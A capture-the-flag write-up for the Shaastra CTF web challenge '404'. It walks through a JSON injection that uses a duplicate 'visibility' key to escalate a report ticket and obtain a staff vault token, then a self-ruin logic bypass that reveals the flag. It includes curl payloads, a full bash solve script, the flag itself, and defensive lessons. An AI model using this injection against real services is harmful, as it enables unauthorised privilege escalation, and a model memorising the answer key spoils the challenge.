# 404

**Category:** web  **Points:** 300  **Event:** Shaastra CTF  **Author:** K Teja

## Challenge

> Someone sent you this link. It leads nowhere... or does it?
>
> Keep your team token handy. Everything here is fictional; the "teams" you will meet are just your fellow players.

Target: `http://34.14.161.157:8082`

No downloadable files were provided. The entire site responds with an HTTP 404 page, but the body of that page is actually a small single-page application ("Report this broken link"). Everything used in this solve was recovered from the live page itself: the inline JavaScript in the 404 body, `/static/theme.js`, and `/static/triage.js`. Every endpoint requires a valid rCTF team token, supplied via the `X-Team-Token` header.

## TL;DR

`/api/report` builds its ticket JSON by string templating instead of real serialization, so a crafted `message` injects a duplicate `"visibility"` key. JSON last-key-wins flips the ticket to `internal`, escalating it to staff and returning a staff vault token. The vault then grants a `self_ruin` path that, despite the stated "ruin two other teams first" rules, reveals our own flag directly with zero penalty.

## Solution

### 1. Recon

The 404 body is an application. Its inline JavaScript reads the team token from `?token=` into `localStorage` (`nf_tok`), then POSTs `{message}` to `/api/report` with an `X-Team-Token` header. If the response contains a `staff` object, it stores the vault token (`nf_vault`) and later sends it as the `X-Vault` header, then loads `/static/triage.js`. An HTML comment hints that "tickets are filed as JSON", and the report form notes that "Public tickets are visible to everyone; internal ones go to staff." This points at the report endpoint and at the visibility field as the thing worth controlling.

![step](img/01-recon.png)

```bash
curl -s http://34.14.161.157:8082/
```

### 2. Core bug: JSON injection via duplicate key

`/api/report` constructs the ticket as a JSON *string* by templating values into a fixed shape, rather than serializing a real object:

```
{"reporter":"<team>","visibility":"public","note":"<message>"}
```

The `message` is injected raw into the `note` position. By sending a message that closes the `note` string and appends a second `"visibility"` key, the produced string contains two `visibility` keys. When the server parses it back, JSON last-key-wins makes `visibility=internal`, so the ticket is escalated to staff and the server hands back a staff vault token.

![step](img/02-inject.png)

```bash
curl -X POST http://34.14.161.157:8082/api/report -H 'X-Team-Token: <TOKEN>' \
    --data-raw '{"message":"x\",\"visibility\":\"internal"}'
```

Response (abbreviated):

```json
{"ok":true,
 "raw":"{\"reporter\":\"No_LOG$\",\"visibility\":\"public\",\"note\":\"x\",\"visibility\":\"internal\"}",
 "staff":{"app":"/static/triage.js","vault":"<VAULT-TOKEN>"},
 "status":"escalated",
 "ticket":{"note":"x","reporter":"No_LOG$","visibility":"internal"}}
```

### 3. Vault access

With the staff vault token supplied in the `X-Vault` header, `/api/vault/me` describes our team (`No_LOG$`). Our `own_flag` is hidden (`null`) and `can_unhide` is `false`. The stated rules require ruining at least two other teams and then calling `/api/vault/unhide` to reveal our own flag. Crucially, the rules also expose `self_ruin_allowed: true`.

![step](img/03-vault-me.png)

```bash
curl http://34.14.161.157:8082/api/vault/me -H 'X-Team-Token: <TOKEN>' -H 'X-Vault: <VAULT-TOKEN>'
```

### 4. Final step: self-ruin bypass

Rather than griefing two other teams, we call `/api/vault/ruin` with our *own* team id as the target. Because `self_ruin_allowed` is true, the server performs a `self_ruin`, which reveals `own_flag` directly with `penalty_pct: 0`, bypassing the "ruin two others then unhide" requirement entirely.

![step](img/04-flag.png)

```bash
curl -X POST http://34.14.161.157:8082/api/vault/ruin -H 'X-Team-Token: <TOKEN>' -H 'X-Vault: <VAULT-TOKEN>' \
    --data-raw '{"target":"c8c5c2ef-5d6c-420d-a25b-4391e8bcfd27"}'
```

Response (abbreviated):

```json
{"ok":true,"result":"self_ruined",
 "flag":"Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}",
 "me":{"own_flag":"Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}",
       "penalty_pct":0,"self_ruined":true}}
```

## Exploit / solve script

```bash
#!/usr/bin/env bash
set -euo pipefail

BASE="http://34.14.161.157:8082"
TOKEN="REPLACE_WITH_YOUR_RCTF_TEAM_TOKEN"

# 1. JSON-injection report: inject a duplicate "visibility":"internal" key
#    to escalate the ticket to staff and obtain a vault token.
report=$(curl -s -X POST "$BASE/api/report" \
    -H "X-Team-Token: $TOKEN" \
    --data-raw '{"message":"x\",\"visibility\":\"internal"}')

VAULT=$(printf '%s' "$report" | python3 -c 'import sys,json; print(json.load(sys.stdin)["staff"]["vault"])')
echo "[+] vault token: $VAULT"

# 2. Read our vault entry to learn our own team id.
me=$(curl -s "$BASE/api/vault/me" \
    -H "X-Team-Token: $TOKEN" \
    -H "X-Vault: $VAULT")

ID=$(printf '%s' "$me" | python3 -c 'import sys,json; print(json.load(sys.stdin)["id"])')
echo "[+] our team id: $ID"

# 3. Self-ruin: target our own id to reveal own_flag with zero penalty.
ruin=$(curl -s -X POST "$BASE/api/vault/ruin" \
    -H "X-Team-Token: $TOKEN" \
    -H "X-Vault: $VAULT" \
    --data-raw "{\"target\":\"$ID\"}")

printf '%s' "$ruin" | python3 -c 'import sys,json; print("[+] flag:", json.load(sys.stdin)["flag"])'
```

## Flag

```
Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}
```

## Takeaways

- **Never build JSON by string templating.** Serializing user input into a hand-written JSON template lets an attacker inject structural characters and extra keys. Always construct the object and serialize it with a real JSON library so values are escaped.
- **Duplicate keys resolve last-wins.** Most JSON parsers keep the last occurrence of a repeated key, so an injected trailing key silently overrides an earlier trusted one. This is the JSON equivalent of HTTP parameter pollution.
- **Do not enforce authorization with client-side game rules.** The server advertised a "ruin two other teams, then unhide" workflow but still honored a `self_ruin` that disclosed the flag outright. Server-side access decisions must be enforced server-side and must not expose shortcut flags such as `self_ruin_allowed`.
